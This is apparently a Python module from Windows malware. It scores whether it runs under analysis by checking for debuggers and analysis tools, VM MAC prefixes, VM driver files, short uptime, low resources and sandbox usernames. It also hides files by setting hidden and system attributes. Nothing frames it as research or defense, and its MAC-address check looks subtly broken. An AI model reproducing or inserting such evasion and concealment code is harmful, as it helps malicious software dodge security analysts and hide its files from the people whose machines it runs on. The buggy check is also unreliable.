import os
import sys
import time
import ctypes
import random
import platform
import psutil

def sleep_jitter(min_s: float = 1.5, max_s: float = 4.5):
    time.sleep(random.uniform(min_s, max_s))

def _uptime_ms() -> int:
    try:
        return ctypes.windll.kernel32.GetTickCount64()
    except Exception:
        return 0

def _check_suspicious_processes() -> bool:
    bad = {
        "procmon.exe", "procmon64.exe", "procexp.exe", "procexp64.exe",
        "wireshark.exe", "fiddler.exe", "x64dbg.exe", "x32dbg.exe",
        "ollydbg.exe", "ida.exe", "ida64.exe", "windbg.exe",
        "pestudio.exe", "pe-bear.exe", "die.exe", "detect-it-easy.exe",
        "sandboxie.exe", "cuckoo.exe", "fakenet.exe",
    }
    for p in psutil.process_iter(["name"]):
        try:
            n = (p.info.get("name") or "").lower()
            if n in bad:
                return True
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
    return False

def _check_mac_vendor() -> bool:
    # VM MAC prefixes (VMware, VBox, QEMU, Hyper-V, Parallels)
    vm_oui = ("00:05:69", "00:0c:29", "00:1c:14", "00:50:56",  # VMware
              "08:00:27", "0a:00:27",                          # VBox
              "52:54:00", "00:16:3e",                          # QEMU / Xen
              "00:15:5d",                                      # Hyper-V
              "00:1c:42")                                      # Parallels
    try:
        import uuid
        mac = uuid.getnode()
        mac_s = ":".join(f"{(mac >> i) & 0xff:02x}" for i in range(0, 48, 8))[::-1]
        return any(mac_s.lower().startswith(p) for p in vm_oui)
    except Exception:
        return False

def is_sandboxed() -> bool:
    """
    Layered sandbox detection. Errs on the side of NOT running
    in an obvious analysis environment.
    """
    score = 0

    # 1. VM artifacts on disk
    vm_files = [
        r"C:\windows\system32\drivers\VBoxMouse.sys",
        r"C:\windows\system32\drivers\vmhgfs.sys",
        r"C:\windows\system32\drivers\vmmouse.sys",
        r"C:\windows\system32\drivers\vmtoolsd.exe",
        r"C:\windows\system32\drivers\vm3dmp.sys",
    ]
    for f in vm_files:
        if os.path.exists(f):
            score += 2

    # 2. VM MAC OUI
    if _check_mac_vendor():
        score += 3

    # 3. Suspicious tooling
    if _check_suspicious_processes():
        score += 5

    # 4. Uptime < 10 min (fresh analysis VM)
    up = _uptime_ms()
    if up and up < 10 * 60 * 1000:
        score += 2

    # 5. CPU / RAM sanity
    try:
        if psutil.cpu_count(logical=False) and psutil.cpu_count(logical=False) < 2:
            score += 2
        if psutil.virtual_memory().total < 2 * 1024 ** 3:
            score += 2
    except Exception:
        pass

    # 6. Username heuristics
    u = (os.getenv("USERNAME") or "").lower()
    if u in ("sandbox", "malware", "virus", "cuckoo", "vm", "test"):
        score += 4

    return score >= 6

def hide_file(path: str):
    """set hidden+system attributes on Windows"""
    try:
        ctypes.windll.kernel32.SetFileAttributesW(str(path), 0x02 | 0x04)  # HIDDEN|SYSTEM
    except Exception:
        pass

def hide_dir(path: str):
    hide_file(path)
